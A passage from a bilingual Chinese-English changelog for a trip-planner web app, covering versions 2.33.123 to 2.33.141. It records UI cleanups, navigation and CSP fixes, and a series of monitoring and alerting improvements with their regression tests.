  - 拔 CSS `.tp-account-edit-overlay` / `.tp-account-edit-dialog` / `.tp-account-edit-title` / `.tp-account-edit-help` / `.tp-account-edit-input` / `.tp-account-edit-actions` / `@keyframes tp-account-edit-fade`（modal-only styles 全清）
  - 新 CSS `.tp-account-hero-name-input` 字體 `var(--font-size-title2)` + `font-weight: 800` 對齊 hero-name 避免 layout jump
- Backend `functions/api/account/profile.ts` 完全未動（PATCH endpoint 已 stable v2.33.122）

### Added

- `tests/unit/account-display-name-edit.tsx`：16 條 regression — modal 完全拔除驗證 + inline state hooks (5 個) + startEdit/cancel/commit 三 helper + JSX render (input onBlur / Enter / ESC / h2 onClick / pencil button 保留 / maxLength 50 / font 對齊) + backend handler 未動

### Verification

- vitest 16/16 pass
- tsc --noEmit clean

## [2.33.141] - 2026-05-28

**Fix — ChangePoiPage titleBar 右上 ✓ submit action 拔除（重複 bottom CTA）**

User feedback 2026-05-28 第二次「右上角紅框移除」(screenshot 加入備選景點 page)。`/change-poi` `/add-entry` `/alternates` 3 mode 共用 `ChangePoiPage`，bottom sticky bar 已有 primary button 同 `submitLabel`（加為備選 / 加入行程 / 置換景點），titleBar 右上 ✓ TitleBarPrimaryAction 完全重複。

### Changed

- `src/pages/ChangePoiPage.tsx`：
  - 拔 `titleBarActions` useMemo（含 `TitleBarPrimaryAction` JSX 與 `handleSubmit` wire）
  - `<TitleBar title={pageTitle} back={goBack} />` 移除 `actions={titleBarActions}` prop
  - `main` useMemo deps array 移除 `titleBarActions`
  - 拔 unused `import TitleBarPrimaryAction`
  - 加 v2.33.141 註解引用 user feedback

### Added

- `tests/unit/change-poi-titlebar-action-removed.test.ts`：7 條 regression — 無 TitleBarPrimaryAction import / 無 titleBarActions useMemo / 無 testid `change-poi-titlebar-submit` / TitleBar 無 actions prop / 全檔無 `titleBarActions` 殘留 / 底部 `change-poi-submit` button 保留 / 註解引用 user feedback

### Verification

- vitest 7/7 pass
- tsc --noEmit clean

## [2.33.140] - 2026-05-28

**Fix — ExplorePage 拔 titleBar 右上 heart action（重複入口）**

User feedback 2026-05-28：「返回已經是回到收藏，不需要右上角的按鈕」。`/explore` page back ← 已 wire `useNavigateBack('/favorites')`，右上 heart icon 點下去也是去 /favorites — 完全重複的入口。

User 同時問：如果 /favorites 沒被其他頁面 link，可以順手刪。實際 audit：
- `src/components/shell/DesktopSidebar.tsx:68` sidebar primary nav 有 `{ href: '/favorites' }`
- `src/components/shell/GlobalBottomNav.tsx:41,49` bottom-nav (authed + guest) 都有 `{ href: '/favorites' }`

→ /favorites 是 primary nav 兩處 link，page 保留不動。

### Changed

- `src/pages/ExplorePage.tsx`：
  - 拔 `TitleBar` 的 `actions={...}` prop 與 heart button JSX（含 testid `explore-favorites-titlebar`）
  - 拔 doc comment 內「TitleBar 右上 ghost action 收藏」描述，加 v2.33.140 註解
  - `back` / `backLabel="返回收藏"` / `goBack = useNavigateBack('/favorites')` 全保留 ← 仍正確 wire 回 /favorites

### Added

- `tests/unit/explore-titlebar-heart-removed.test.ts`：7 條 regression — TitleBar 無 actions / testid 不存在 / back+backLabel 保留 / useNavigateBack 仍 wire / 註解引用 user feedback / sidebar+bottom-nav 仍 link /favorites

### Verification

- vitest 7/7 pass
- tsc --noEmit clean

## [2.33.139] - 2026-05-28

**Fix — titleBar SaveStatus 拔除 + back nav 全改 explicit URL**

User feedback 2026-05-28 QA 截圖：
1. titleBar 右上「即將儲存…」/「儲存中…」狀態 noise，user 不需要看（auto-save 默默完成，失敗才需告知）
2. 回前頁不該用 history `navigate(-1)`，要明確指定 prev URL

### Changed

#### (A) titleBar SaveStatus 拔除（EditEntryPage + EditTripPage）

- `src/pages/EditEntryPage.tsx`：
  - 移除 `import SaveStatus`、`derivedSaveState`、`titleBarActions`
  - `<TitleBar>` 不再傳 `actions` prop — 右上完全 silent
  - 拔 `[error, setError]` useState — UI 不讀，改 showToast 直接呈現
  - handleSave 失敗 path + delete-stop catch 全走 `showToast(msg, 'error', 6000)` 對齊 mockup spec
- `src/pages/EditTripPage.tsx`：同樣 pattern
- `SaveStatus` component 本身保留（TimelineRail inline + TravelPillDialog footer 仍用）

#### (B) Back navigation 永遠走 explicit URL

- `src/hooks/useNavigateBack.ts`：拔 `window.history.length > 1 ? navigate(-1) : navigate(fallbackPath)` 二分法 → 永遠 `navigate(fallbackPath)`
  - Footgun fix：history 含 external referrer / login redirect 時 `navigate(-1)` 跳到非預期 URL；open in new tab 也走 fallback 正確
- `src/pages/CollabPage.tsx` `handleBack()`：拔同樣的 history check，改 `if (tripId) navigate('/trips?selected=:id') else navigate('/trips')`
- 4 處 stale docstring 註解（NewTrip / EditTrip / EntryAction / AddStop）改寫對齊「explicit URL via useNavigateBack」現狀

### Added

- `tests/unit/silent-savestatus-explicit-back-nav.test.ts`：12 條 regression
  - (A) EditEntryPage / EditTripPage 不再 import SaveStatus / 不傳 actions / 失敗仍 showToast
  - (B) useNavigateBack 永遠 navigate(fallback) / CollabPage 改 explicit URL
  - 全 codebase grep — `src/pages` `src/hooks` `src/components` 0 個 `navigate(-N)` 殘留（排除 docstring）

### Verification

- vitest 12/12 pass
- tsc --noEmit clean

## [2.33.138] - 2026-05-28

**Fix — EditEntryPage 備選 row mobile layout 過窄**

QA browser sweep 2026-05-28 mobile (390px) `/trip/.../stop/:eid/edit` 截圖發現：備選 row 內 `alt-extra-chip.hours` 含整週營業時段 string (`星期一: 10:00 – 20:30 星期二: ...`)。Mobile viewport 下 `alt-actions` 4 個 button × 44px ≈ 200px 把 meta column 擠到 ~120px，hours chip 文字被迫斷成單字垂直堆疊，視覺像 textarea 高度爆屏。

### Changed

- `src/pages/EditEntryPage.tsx` `SCOPED_STYLES`：加 `@media (max-width: 640px)` rule
  - `.tp-edit-entry-alt-row` `flex-wrap: wrap` + `align-items: flex-start`
  - `.tp-edit-entry-alt-meta` `flex-basis: calc(100% - 28px)` 取近全寬（扣 order chip）
  - `.tp-edit-entry-alt-actions` `flex-basis: 100%` + `justify-content: flex-end` + `margin-top: 4px`，actions 換到 meta 下方 align right
- Desktop layout (`>640px`) 完全不影響 — base `.tp-edit-entry-alt-row` 仍 row flex

### Added

- `tests/unit/edit-entry-alt-row-mobile.test.ts`：7 條 — media query breakpoint / mobile flex-wrap / meta flex-basis / actions full-width align-end / root cause comment / desktop base 未改

### Verification

- vitest 7/7 pass
- tsc --noEmit clean

## [2.33.137] - 2026-05-28

**Fix — EditEntryPage 400 "無有效欄位可更新" race + SaveStatus titleBar UI 對齊 mockup**

Prod QA 2026-05-28：rayschiu 編輯 entry 781（okinawa-trip-2026-HuiYun, 天久琉貿樂市）顯示「景點儲存失敗 (400)」，且錯誤訊息出現在 TitleBar 違反 mockup 設計。

### Bug A — 400 empty-body race (auto-save)

D1 `api_logs` 過去多次 `DATA_VALIDATION: 無有效欄位可更新` 是同一個 bug。Root cause：
- `dirty` useMemo 比對 `originalRef.current.*` 但 ref 不在 memo deps（refs 不 trigger re-eval）
- `handleSave` 內 body assembly 做同樣 ref 比對
- 若 dirty 計算後、handleSave 跑前外部路徑（如 prior save success hook、`useEffect[entry]` refetch）把 `originalRef` 寫到與 current state 一致，`dirty` 仍 stale=true 但 `body={}`
- requests.push 仍 fire → backend `buildUpdateClause(body, ALLOWED_FIELDS)` return null → 400

**Fix** `src/pages/EditEntryPage.tsx`：
- entry body push 前檢 `Object.keys(body).length > 0` — empty body 表示資料其實沒變，跳過 request
- requests.length === 0 → 早 return 不走 success path 寫 originalRef（避免奇怪 state lock）

### Bug B — error UI 違反 mockup (`docs/design-sessions/2026-05-11-entry-time-segment-mode-edit.html` L789)

Mockup spec：「儲存失敗 → 重試 button + toast error」。實作 v2.33.108 auto-save ship 時把 error 顯示在 `SaveStatus` titleBar inline `（{error}）`，且 body 內也 inline `<InlineError>` — 雙顯且違 mockup。

**Fix**：
- `src/components/shared/SaveStatus.tsx`：拔 `tp-save-status-error-detail` inline span + testid `save-status-error`。error state 只保 ⚠ icon + "儲存失敗" label + 重試 button。error 訊息寫進 `aria-label` 給 screen reader
- `src/pages/EditEntryPage.tsx`：handleSave fail path（partial fail + catch）加 `showToast(msg, 'error', 6000)` 顯細節
- 拔 body 內 `data-testid="edit-entry-save-error"` `<InlineError>`（duplicate of toast）
- 保留 `data-testid="edit-entry-validation"` `<InlineError>`（form-level user 知哪個欄位錯）

### Added

- `tests/unit/edit-entry-empty-body-race-fix.test.ts`：12 條 — race guard 3 cases / SaveStatus mockup-align 4 cases / handleSave toast wiring 4 cases / mockup spec source-of-truth 1 case

### Verification

- vitest 12/12 pass + 既有 `edit-entry-page.test.tsx` 31/31 pass (no regression)
- tsc --noEmit clean

## [2.33.136] - 2026-05-28

**Fix — FOUC dark-mode init 改 external script 避開 CSP block**

Daily-check Sentry 偵測到 issue `7506089366`「Blocked 'script' from 'inline:'」累積 260 events / 22 users。Root cause：v2.33.117 dark mode FOUC fix 把同步 init 邏輯放 `index.html` `<body>` inline `<script>`，但 v2.33.60 round 14 CSP `script-src 'self' https://static.cloudflareinsights.com https://maps.googleapis.com` 沒帶 `'unsafe-inline'`/nonce/hash → 瀏覽器 block inline script → 第一個 paint 沒套 dark class，user 看到 FOUC，CSP report endpoint 持續累積 violation。

### Changed

- `index.html`：拔 inline `<script>` block，改為 `<script src="/dark-mode-init.js"></script>`（sync，無 `defer`/`async`，仍 block render 維持 FOUC 防護）
- `public/dark-mode-init.js`：新檔，內容 mirror 原 inline 邏輯 + 加 `document.body` 不存在時 `DOMContentLoaded` fallback（external script 可放 head 也安全）
- `tests/unit/index-html-fouc-dark.test.ts`：refactor — 鎖 inline 字串不再出現 + external script tag 存在 + sync (no defer/async) + 順序 (在 reactRoot/main.tsx 之前) + 從 `public/dark-mode-init.js` 驗 content mirror

### Verification

- vitest 11/11 pass (regression suite)
- tsc clean
- CSP `script-src 'self'` 已涵蓋 same-origin `/dark-mode-init.js`，deploy 後 Sentry 7506089366 應停止累積

## [2.33.135] - 2026-05-27

**Fix (HOTFIX) — `/api/health` 加 middleware public bypass**

PR3 v2.33.126 加 `/api/health` endpoint 但忘記加進 `functions/api/_middleware.ts` 公開白名單 → 外部 UptimeRobot / Pingdom curl 永遠收 401 AUTH_REQUIRED，endpoint 形同虛設。Forensic 時 `curl https://trip-planner-dby.pages.dev/api/health` 發現的。

### Changed

- `functions/api/_middleware.ts`：加 `GET /api/health` bypass（與 `/api/poi-search` 同 pattern）
- `tests/unit/api-health-endpoint.test.ts`：加 regression 驗 middleware bypass 存在

### Verification

- vitest 13/13 pass
- tsc clean
- 待 deploy 後 `curl https://trip-planner-dby.pages.dev/api/health` 應回 200 + JSON

## [2.33.134] - 2026-05-27

**Feat — funnel-guard 3-layer probe + CF alertAdminTelegram observability**

Forensic from forgot-password silent fail incident（rayschiu@fetci.com 沒收到信，CF Worker 也沒響 Telegram alert）。雙修：

### Part 1: funnel-guard 加 public DNS + HTTPS reach probe

之前 `is_funnel_healthy` 只檢 local `tailscale serve status` → 完全錯失 incident（TS 控制平面說 funnel on，但 public DNS NXDOMAIN）。改 3-layer probe：

- **L1 local**: AllowFunnel + Proxy jq query（原邏輯保留）
- **L2 DNS**: multi-resolver fallback `1.1.1.1 → 8.8.8.8 → 9.9.9.9 → 208.67.222.222`（first non-empty IP 勝）— 實測 `1.1.1.1` 對 `.tail2750c0.ts.net` 永久 NXDOMAIN 但其他 OK，也是 CF Worker forgot-password 530 的真正 root cause
- **L3 reach**: `curl --resolve` 強制走 public IP（避過本機 MagicDNS），任何 3-digit HTTP code 算 reachable（不需 200 — TCP+TLS handshake 過了就行），10s timeout 涵蓋 DERP relay cold path

任一層 fail → `is_funnel_healthy` return 非 0 → 觸發 `heal_funnel` reset + 重註冊 funnel + throttledAlert。Portable array syntax（bash + zsh 都跑）。

### Part 2: CF alertAdminTelegram 強化 log + admin test endpoint

之前 alertAdminTelegram 失敗只 `console.warn`（wrangler tail default filter 掉）→ forensic 完全沒 trace。

- **`functions/api/_alert.ts`**：env 缺 `console.warn` → `console.error`（wrangler tail 預設顯示）；呼叫前 `console.log` "sending" 含 token prefix(10) + chat tail(4) + msg preview(80) + msgLen；成功 `console.log` "sent OK" 含 status + elapsedMs；非 2xx + fetch error 都 `console.error` 含 elapsedMs + aborted flag + token/chat prefix（forensic 比對是否與 expected match）
- **`functions/api/admin/test-alert.ts`** NEW：admin-only `POST /api/admin/test-alert` 觸發 alertAdminTelegram + 回 diag（env 狀態 + token prefix + chat tail），給 prod forensic 用。配合 `wrangler pages deployment tail` 看 console output 立即知道失敗點

### Added

- `tests/unit/funnel-guard-public-probe.test.ts`：13 條 — 3-layer 流程 / multi-resolver fallback / portable syntax / curl --resolve / 3-digit reachable / docstring incident reference
- `tests/unit/cf-alert-observability.test.ts`：8 條 — log 強化 / elapsedMs / token prefix surface / test endpoint admin gate

### Verification

- 實機 smoke funnel-guard：bash + zsh 都跑 → healthy
- 21/21 vitest pass
- tsc --noEmit clean
- 待 deploy 後 `curl -X POST .../api/admin/test-alert` + `wrangler pages deployment tail` 觀察 forensic forgot-password silent fail root cause

## [2.33.133] - 2026-05-27

**Fix (HOTFIX) — throttled-alert.sh sourced-vs-exec guard 拔掉**

PR1 v2.33.124 helper 開頭加的 `if [ "${0##*/}" = "throttled-alert.sh" ]; then exit 2` guard 在 zsh launchd 環境下誤判（FUNCTION_ARGZERO option 預設 ON → sourced file 內 `$0` = sourced filename 而非 caller name）→ funnel-guard 每 120s exit 2，stdout log 自 ship 時 ~12:00 起完全停寫，**~6hr orphan 期間若有 funnel drift 不會 auto-heal**。實機驗證：stdout 停 11:52，stderr 持續寫 "do not execute directly" 至 18:42 被本 hotfix 修。

### Changed

- `scripts/lib/throttled-alert.sh`：移除 sourced-vs-exec guard block。沒有實際安全 risk 需要 guard（手動誤跑只是 define function 沒呼叫，無 side effect）。
- `tests/unit/throttled-alert-helper.test.ts`：原 "禁止 standalone exec" assertion 改為 regression negative — `expect(HELPER).not.toMatch('source this file...')` 防再 regress。

### Verification

- 實機 smoke：refactored funnel-guard 跑 healthy，state file 寫入正確
- vitest 15/15 pass
- 本 hotfix merge 後需重啟 funnel-guard launchd

### Lesson

v2.33.124 review 階段沒 launchd-context test，只跑 user shell（FUNCTION_ARGZERO 行為不同）。未來 helper 改動需 `launchctl kickstart -k ... && tail stderr` 觀察 5 min 確認 prod env 對。

## [2.33.132] - 2026-05-27

**Feat — daily-check `queryAuditAnomaly` (G14)**

監控告警統一設計 P2/P3 follow-up #3 of 3（完）。修 G14：之前 `audit_log` 表完全沒被 daily-check 查，異常 mutation pattern（script abuse / restore loop / 突發 delete）只能事後翻 D1 才知道。

### Added

- `scripts/daily-check.js` 新增 `queryAuditAnomaly()` 並接進 Promise.allSettled idx 8：
  - **heavyUsers**: 24h 內 `changed_by_user_id` > **200 mutations** → `warning`（一般 user < 50/day）
  - **heavyTrips**: 24h 內 `trip_id != 'system'` > **100 mutations** → `warning`（重度編輯也 < 50）
  - **criticalDeletes**: 24h 內 `action='delete'` on `trips`/`users` 表 > **10** → `critical`（罕見操作）
  - LIMIT 10 result rows 避免報告爆量
- `calcSummary` 加 auditAnomaly 第 8 個 section 參與 critical/warning/ok 統計
- report object 加 `auditAnomaly` field 給 daily-report.js / Telegram summary 取
- `tests/unit/daily-check-audit-anomaly.test.ts`：15 條 — 3 threshold 常數 / 5 SQL query shape / 3 status classification / 4 main pipeline wiring

### Verification

- vitest 15/15 pass
- tsc --noEmit clean

### Series complete — 監控告警統一設計 9 PR 全 ship

| PR | 版本 | Gap |
|---|---|---|
| #1 | v2.33.124 | throttled-alert helper |
| #2 | v2.33.125 | 前端 global error + JSON.parse silent |
| #3 | v2.33.126 | /api/health + uptime monitor doc |
| #4 | v2.33.127 | detached spawn exit code + cron alert |
| #5 | v2.33.128 | /internal/mail/send observability |
| #6 | v2.33.129 | backend 5xx + SSE timeout + ServerStatusBanner |
| #7 | v2.33.130 | apiClient 429 retry-after + 1 retry |
| #8 | v2.33.131 | log retention sweep |
| #9 | v2.33.132 | daily-check audit_log anomaly query |

Design proposal P0/P1/P2/P3 全修；defer 清單剩 G12 Sentry Terraform（doc spec + manual audit 已足）。

## [2.33.131] - 2026-05-27

**Infra — log retention sweep (G13)**

監控告警統一設計 P2/P3 follow-up #2 of 3。修 G13：`scripts/logs/` 下檔案無 TTL，累積。Mac OS 內建 `newsyslog` 對 per-date filename 模式不適用，改寫 zsh sweep script 走 `find -mtime` + truncate。

### Added

- `scripts/log-rotate.sh`：
  - Rule 1：`find -type f \( -name '*.log' -o -name '*.err' \) -mtime +30` → delete（per-date files）
  - Rule 2：oversized single-file logs (`api-server-stdout.log` / `request-job-stderr.log`) > 10MB → `tail -c 50%` truncate 保留尾段
  - Rule 3：高頻 log (`api-server-stderr.log` / `funnel-guard/*.log`) > 1MB tighter cap
  - 輸出 deleted/truncated count（PR4 exit code wrapper 自動接 alert：first success → recovery alert，非 0 → failed alert）
- `scripts/tripline-api-server.ts` 新 schedule：`scheduleDailyScript(3, 30, 'zsh', ['scripts/log-rotate.sh'], 'log-rotate')`
- `tests/unit/log-rotate-script.test.ts`：10 條 — retention 常數 / 3 rule source-grep / set -eo pipefail / summary 對齊 PR4 alert / api-server schedule wiring

### Verification

- 實機 sanity run：刪 26 個 > 30 天舊 log file（4/22 之前的 api-server per-date logs + legacy tripline-api-2026-04-* + request-job-stdout）
- vitest 10/10 pass
- tsc --noEmit clean

## [2.33.130] - 2026-05-27

**Feat — apiClient 429 Retry-After 解析 + 1 次 idempotent retry (G10)**

監控告警統一設計 P2/P3 follow-up #1 of 3。修 G10：之前 429 直接 throw 到 toast，user 看「rate limit」即使 backend 暗示 1s 後可重試也得手動再點。

### Added

- `parseRetryAfter(header)` export — RFC 7231 `Retry-After` parser（支援 delta-seconds + HTTP-date 兩種形式）+ 30s 上限（避免 UI 卡太久）
- `apiFetch` 內部 retry 邏輯：429 + idempotent method (GET/HEAD) → wait Retry-After → 1 次 retry；POST/PATCH/DELETE 不 retry（避免 double-mutate）
- `signal.aborted` 在 wait 期間被 abort → throw NET_TIMEOUT 不發第二次 fetch
- `tests/unit/api-client-429-retry.test.ts`：14 條 — parseRetryAfter 7 cases (null/empty/delta-sec/上限/HTTP-date 未來/過去/超 30s/無效) + apiFetch retry path 7 cases (GET success retry / GET 2nd 429 throw / POST 不 retry / PATCH 不 retry / 無 Retry-After fallback 1s / signal abort / 200 不 retry)

### Verification

- vitest 14/14 pass
- tsc --noEmit clean

## [2.33.129] - 2026-05-27

**Feat — backend 5xx 即時 alert + SSE poll timeout + ServerStatusBanner**

監控告警統一設計 6 PR 系列 **#6 of 6（完）**。三項 P1 gap 一次併修。

### Changed

- **G5 `functions/api/_middleware.ts`**：unhandled 5xx catch path 加 `console.error`（含 method/path/duration/source/error/stack 前 500 字）+ `alertAdminTelegram`（之前只進 api_logs，daily-check 24h batch 才知道）。`context.waitUntil` 包 alert 不阻 response。
- **G9 `src/hooks/useRequestSSE.ts`**：`pollOnce` 加 `AbortController` 10s timeout（之前 fetch 沒 timeout，CF Worker stuck 時 promise 永不 resolve，下輪 setInterval fire 仍卡，user 看到 spinner 永遠不動）。10s 是 conservative（CF p99 < 1s），timeout 後 next tick retries。

### Added

- **G11 `src/components/ServerStatusBanner.tsx`**：sticky top-of-page banner 訂閱 `useOnlineStatus()`，offline 時提示「連線中斷，等待恢復網路中。已輸入的資料會在連線後自動上傳。」online 不 render（zero overhead）
- mount 在 `src/entries/main.tsx` ErrorBoundary > BrowserRouter > DarkModeInit 旁
- `tests/unit/monitoring-pr6-regression.test.tsx`：11 條 — G5 source-grep × 4 + G9 abort source-grep × 4 + G11 render (online null / offline alert + mount point)

### Verification

- vitest 11/11 pass
- tsc --noEmit clean

### Series complete — 監控告警統一設計 6 PR 系列

| PR | 版本 | Gap | 已 ship |
|---|---|---|---|
| #1 | v2.33.124 | throttled-alert helper | ✅ |
| #2 | v2.33.125 | 前端 global error + JSON.parse silent | ✅ |
| #3 | v2.33.126 | /api/health + uptime monitor doc | ✅ |
| #4 | v2.33.127 | detached spawn exit code + /tp-daily-check alert | ✅ |
| #5 | v2.33.128 | /internal/mail/send observability hook | ✅ |
| #6 | v2.33.129 | backend 5xx + SSE timeout + ServerStatusBanner | ✅ |

完整 design proposal 對應 P0/P1 gap 全修；P2/P3 deferred 進 TODOS。

## [2.33.128] - 2026-05-27

**Fix — /internal/mail/send observability hook (G2)**

監控告警統一設計 6 PR 系列 **#5 of 6**。修 P0 silent SMTP fail：之前 mail send timeout / Gmail SMTP auth failure 只 logError 到 mac mini stderr，CF Worker caller 已 commit DB（OAuth token / invitation）但 user 收不到信，admin 完全不知道。

### Changed

- `scripts/lib/mailer-handler.ts`：
  - 新 `MailSendResult` interface + `MailHandlerDeps.onSendResult?: (result: MailSendResult) => void` optional hook
  - 成功 / 失敗 path 都 fire hook（fire-and-forget，hook throw 不影響 HTTP response，只 logError）
  - 新增 `elapsedMs` field 給觀測 SMTP latency
- `scripts/tripline-api-server.ts`：注入 `onSendResult` callback → `throttledAlert(key='mail-<template>', state)`
  - 成功 → `healthy` state（recovery 自動 trigger，從 failed → healthy 1 次 alert）
  - 失敗 → `failed` state 含 `template/to/subject(80)/error(200)/重發 hint`（"user 可重新 trigger 該流程"）
  - per-template key：password-reset 失敗 alert 不會跟 invitation flood 在一起

### Added

- `tests/unit/mailer-handler-onsendresult.test.ts`：8 條 — hook fire success/failure path + hook throw 不影響 response + api-server source-grep（callback 形狀 / per-template key）

### Verification

- 既有 `tests/unit/mailer-handler.test.ts` 18/18 pass（新欄位 optional，backward-compat）
- 新 `mailer-handler-onsendresult.test.ts` 8/8 pass
- tsc --noEmit clean

### Behavior change

- 之前 SMTP fail → 只 stderr，admin 第二天 daily-check 才看到（甚至 daily-check 沒查 mailer log）
- 現在 SMTP fail → Telegram 即時 alert（throttled 1hr per template）+ recovery alert 自動發
- User 流程不變（CF caller 仍回 500），admin alert 含完整 context 可決定要不要手動重 trigger CF endpoint

## [2.33.127] - 2026-05-27

**Fix — api-server cron 失敗 / detached spawn 非 0 exit 加 throttledAlert**

監控告警統一設計 6 PR 系列 **#4 of 6**。修兩個 P0 silent fail，用 PR1 的 throttledAlert helper 統一 throttle 規則。

### Changed

- `scripts/tripline-api-server.ts`：
  - **G3 fireScheduleScript exit code wrapper**：之前 detached spawn 只 listen `child.on('error')`（catch spawn ENOENT），不檢查 `child.on('exit')` 的 code/signal → npm script crash / node 路徑失效時完全 silent skip。
    - 新增 `child.on('exit')`：code=0 → `throttledAlert(state='healthy')` 觸發 recovery alert（若先前曾 fail）；非 0 → `throttledAlert(state='failed')` 含 cmd/args/log 路徑指引
    - `child.on('error')` + setup catch 路徑也走 throttledAlert（key=`script-spawn-` / `script-setup-`）
  - **G8 fireSchedule processLoop unhandled error**：之前只 `logError`，silent。對齊 `/tp-request` alertAdminTelegram pattern → `throttledAlert(key='cron-<label>', state='failed')` 含 skill / error 前 200 字
- `scripts/tripline-api-server.ts`：import `throttledAlert` from `./_lib/cron-shared`

### Added

- `tests/unit/api-server-cron-alert.test.ts`：10 條 regression — exit code 0/non-0 path / spawn error / setup catch / processLoop unhandled / dedup key 命名一致

### Verification

- vitest 10/10 pass
- tsc --noEmit clean

### Impact

- google-poi-refresh / auth-cleanup 之後 exit 0 會 trigger 一次 healthy alert（throttledAlert recovery 機制），1hr throttle 後 silent；exit 非 0 立刻 alert 1 次，1hr 內同 state silent
- 已知 cron loop unhandled exception 之前是「daily-check 第二天看到 stale data 才知道」→ 改成「失敗當下 Telegram」

## [2.33.126] - 2026-05-27

**Feat — GET /api/health endpoint + uptime monitor doc**

監控告警統一設計 6 PR 系列 **#3 of 6**。給外部 uptime monitor pin CF Pages 邊緣健康，不用等 daily-check 24h batch。

### Added

- `functions/api/health.ts`：public `GET /api/health`，無 auth，回 `{ status: healthy|degraded|unhealthy, checks: { d1, googleMapsKey }, ts }`
  - D1 fail → 503 unhealthy（critical）
  - Google Maps key missing → 200 degraded（仍 serve non-Maps 流量）
  - 全 ok → 200 healthy
  - **不**檢查 mac mini api-server / funnel — 那些走 funnel-guard launchd + daily-check.js（職責分離 + 避 single point of failure）
- `docs/monitoring/uptime-monitor.md`：給 UptimeRobot / Pingdom / curl cron 三選一設定 + 與既有 monitoring 的關係表
- `tests/unit/api-health-endpoint.test.ts`：12 條 — endpoint shape / public no-auth / 3 status path / doc 完整性

### Verification

- vitest 12/12 pass
- tsc --noEmit clean

## [2.33.125] - 2026-05-27

**Fix — 前端 global error listeners + AI 健檢 findings_json silent fail**

監控告警統一設計 6 PR 系列 **#2 of 6**。修兩個 P0 silent fail：

### Changed

- `src/lib/sentry.ts`：加 `installExplicitGlobalErrorListeners()` — `window.addEventListener('error' | 'unhandledrejection')` 全 mode 安裝
  - Dev mode + prod 無 DSN：`logOnly:true` → 至少 `console.error` 出 trace（之前 dev unhandled rejection 完全靜默）
  - Prod 有 DSN：`logOnly:false` → 額外 lazy import `@sentry/react` captureException（防禦性 — Sentry 7+ `globalHandlersIntegration` 預設已啟用，explicit listener 保 init fail 或 integrations override 不會 silent）
  - Idempotent `_globalListenersInstalled` flag 防 double install
  - Sentry import rename `ErrorEvent → SentryErrorEvent` 避撞 DOM `ErrorEvent`
- `functions/api/trips/[id]/health-check.ts:97-120`：GET findings_json JSON.parse catch 不再 swallow
  - `console.error` 含 `tripId` / `reportRequestId` / `rawPreview` (120 字)
  - `alertAdminTelegram` 1 次 admin Telegram 含完整 context（user 仍看到空 array，避免整頁卡死；admin 自動知道有壞 row 要查）

### Added

- `tests/unit/sentry-global-listeners.test.ts`：10 條 regression — 3 init path (dev / prod-no-dsn / prod-dsn) + 2 listener tags + idempotent guard + lazy import + 健檢 catch 路徑

### Verification

- `vitest` 10/10 pass
- `tsc --noEmit` 全綠

## [2.33.124] - 2026-05-27

**Infra — throttled-alert helper（funnel-guard state-machine 抽通用）**

第一個批次的 **監控告警統一設計** PR（6 of 6 計劃中 #1）。抽出 funnel-guard 的 state-transition / 1hr throttle 邏輯成共用 helper，給後續 alert callers (mail, cron, 5xx) 共用，避免重複實作 + 確保所有 alert 一致 throttle 規則。

### Added

- `scripts/lib/throttled-alert.sh` — sourceable shell helper（zsh/bash）`throttled_alert "<key>" "<state>" "<message>" [ttl_sec]`。包 send-telegram.sh 加 dedup key + state file 自動寫 + send 失敗不更新 ts。Key sanitize 防 path traversal。
- `scripts/_lib/cron-shared.ts` 新 export `throttledAlert(key, newState, message, options?)` + 純函式 `shouldSendAlert(prevState, newState, prevTs, now, ttlSec)` 供 unit test。Default state dir `~/.gstack` (fallback `/tmp`)。
- `tests/unit/throttled-alert-helper.test.ts` 15 條 regression：state-transition rules（recovery / steady silent / unknown→healthy silent / state change / throttle window in/out）+ source-grep funnel-guard 遷移 + helper guard 條件。

### Changed

- `scripts/funnel-guard/guard.sh` 移除內含的 `read_state` / `write_state` / `should_alert` / `maybe_alert` 函式（共 ~60 行），改 source `scripts/lib/throttled-alert.sh` + 用 `throttled_alert "funnel-guard" ...` 三呼。行為對齊：同 throttle window + 同 state file format（key="funnel-guard" → `/tmp/throttled-alert-funnel-guard.state`，舊 `/tmp/funnel-guard.state` 會被忽略 → 第一次 install/upgrade 等於 fresh state，behavior 一致 unknown→healthy silent）。
- `STATE_FILE` / `ALERT_THROTTLE_SEC` 變數移除（helper 內部管理）。

### Verification

- 實機 smoke test：refactored guard.sh 跑 healthy + 二次跑 cached state 行為對齊原 v2.33.123（unknown→healthy silent）
- `npx vitest run tests/unit/throttled-alert-helper.test.ts` 15/15 pass
- `npx tsc --noEmit` 全綠
- `zsh -n` 兩 shell script

## [2.33.123] - 2026-05-26

**Infra — funnel-guard launchd job：auto-heal Tailscale funnel :443 drift + Telegram alert**

關 P1 TODO「Funnel-guard launchd 護衛」。Tailscale funnel `:443` 反覆被 macOS update / GUI app / brew 改成 `serve` (tailnet only) → CF Worker public `/trigger` 全 530。已第 3 次（v2.33.111 紀錄）+ 本次開發中第 4 次發生（guard.sh 在實機自動修復）。

### Added

- `scripts/funnel-guard/guard.sh`：drift detect (jq parse `tailscale serve status --json`) + heal (`serve reset` + `funnel --bg --https=443 http://127.0.0.1:8080`) + Telegram alert via existing `scripts/lib/send-telegram.sh`
  - State-transition alerting：避免 sustained drift loop Telegram flood。state cache `/tmp/funnel-guard.state`，rule 表：healthy steady silent / recovery 永遠 alert / 同 state 1hr throttle
  - Kill-switch `.disabled` file：incident response 時暫停 auto-heal（`touch scripts/funnel-guard/.disabled`）
  - Telegram env loader：line-by-line scan 只 export `TELEGRAM_*` key（`.env.local` 含 multi-line JSON / `<` chars 無法整檔 source）
- `scripts/com.tripline.funnel-guard.plist`：launchd job，StartInterval=120, RunAtLoad=true, KeepAlive.SuccessfulExit=false, ThrottleInterval=10（對齊 api-server plist 模式）
- `scripts/funnel-guard/install.sh`：idempotent symlink + bootout/bootstrap，prereq check（tailscale + jq + guard.sh +x）
- `scripts/funnel-guard/README.md`：install / drift test / 緊急停用 / alert 頻率設計 / 偵錯
- `.gitignore`：`scripts/funnel-guard/.disabled` exclude

### Design tradeoffs

- **不開 sudo NOPASSWD**：`tailscale funnel` user perm 透過 tailscaled socket 即可，少一個攻擊面
- **Telegram via `send-telegram.sh` 而非 api-server endpoint**：guard 不依賴 api-server 健康（api-server crash 時仍能 alert）
- **Polling 120s 而非 WatchPaths**：tailscale config 內部結構不公開，version drift 風險高；120s + 8s CF timeout + 30min cron 兜底，足夠覆蓋
- **每次 heal 都通知（receive throttle）**：drift 頻率是外部 root cause 訊號

### Verification

